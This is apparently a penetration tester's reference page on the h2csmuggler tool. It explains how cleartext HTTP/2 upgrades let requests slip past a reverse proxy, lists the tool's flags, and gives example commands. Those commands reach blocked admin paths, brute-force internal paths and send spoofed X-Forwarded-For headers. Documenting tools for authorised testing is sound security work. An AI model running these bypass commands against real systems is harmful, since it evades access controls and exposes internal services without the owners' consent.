# h2csmuggler

**Tags:** `#h2csmuggler` `#h2c` `#HTTP2` `#RequestSmuggling` `#webappsec` `#web`

BishopFox's tool for **h2c smuggling**. A reverse proxy that forwards the cleartext HTTP/2 upgrade headers (`Upgrade: h2c`, `HTTP2-Settings`, `Connection: Upgrade, HTTP2-Settings`) to an h2c-capable back end ends up tunnelling a raw HTTP/2 connection. Every later request on that tunnel goes straight to the back end, **past the proxy's path rules, auth, and header rewriting**. It works over HTTPS edges too, because the upgrade is negotiated with the back end, not with the TLS-terminating proxy.

**Source:** https://github.com/BishopFox/h2csmuggler (last commit 2020-09-15)
**Install:** `git clone https://github.com/BishopFox/h2csmuggler.git`. The only dependency is `h2`, which is **already present on Kali** (`python3-h2` 4.3.0). Elsewhere, install it in a venv with `pip install h2`. It runs on Linux, macOS, and Windows (pure Python).

```bash
# Is this proxy endpoint forwarding h2c upgrades?
python3 h2csmuggler.py -x https://target.com/api/ --test
```

---

## Flags

Verified against the argparse block and `-h` output:

| Flag | Default | Description |
|---|---|---|
| `url` (positional) | – | The **smuggled** request's URL, i.e. what to fetch through the tunnel (`http://localhost/admin`, `http://backend/internal`) |
| `-x, --proxy` | – | The edge or proxy URL to tunnel through |
| `-t, --test` | off | Test the single `-x` proxy for h2c forwarding |
| `--scan-list` | – | File of URLs to test (use paths, not just hosts) |
| `--threads` | `5` | Threads for `--scan-list` |
| `-X, --request` | `GET` | Smuggled verb |
| `-d, --data` | – | Smuggled body |
| `-H, --header` | – | Smuggled header (repeatable) |
| `-i, --wordlist` | – | Paths to brute-force over the tunnel (multiplexed as HTTP/2 streams) |
| `--upgrade-only` | off | Drop `HTTP2-Settings` from the outgoing `Connection` header. Some proxies only forward a bare `Upgrade` |
| `-m, --max-time` | `10` | Socket timeout in seconds |
| `-v, --verbose` | off | Verbose output |

---

## Usage

```bash
# 1. Sweep proxied paths found during content discovery. Results go to stdout, TLS/timeout noise to stderr
python3 h2csmuggler.py --scan-list urls.txt --threads 5 2>errors.txt 1>results.txt

# 2. Reach a path the proxy blocks
python3 h2csmuggler.py -x https://target.com/api/ http://localhost/admin

# 3. Brute-force internal paths over the tunnel
python3 h2csmuggler.py -x https://target.com/api/ -i /usr/share/seclists/Discovery/Web-Content/common.txt http://localhost/

# 4. Smuggle a request carrying headers the proxy would normally strip or overwrite
python3 h2csmuggler.py -x https://target.com/api/ -H "X-Forwarded-For: 127.0.0.1" http://localhost/dashboard
```

> [!note] **False positives on plain `http://`:** an h2c-capable *proxy* may answer the upgrade itself instead of forwarding it (README). Hits on **HTTPS** edges are usually true positives, because h2c is only meant for cleartext connections. Confirm with example 2: a response from a path the proxy blocks proves the bypass.

> [!warning] Over the tunnel you are talking to the back end **without** the proxy's controls. Keep to in-scope paths, and treat anything reachable this way, including cloud metadata via a `Host`-routed back end, as a finding to report, not to explore at length.

> [!note] **See also:** [[Techniques/HTTP Request Smuggling|HTTP Request Smuggling]] (h2c section and the full desync family), [[Tools/Web/smuggler|smuggler]] (HTTP/1.1 CL/TE scanner), [[Techniques/WebSockets|WebSockets]] (the same "proxy blindly tunnels an upgrade" class, via `Upgrade: websocket`).

---

*Created: 2026-11-06*
*Updated: 2026-11-06*
*Model: claude-opus-5-5*
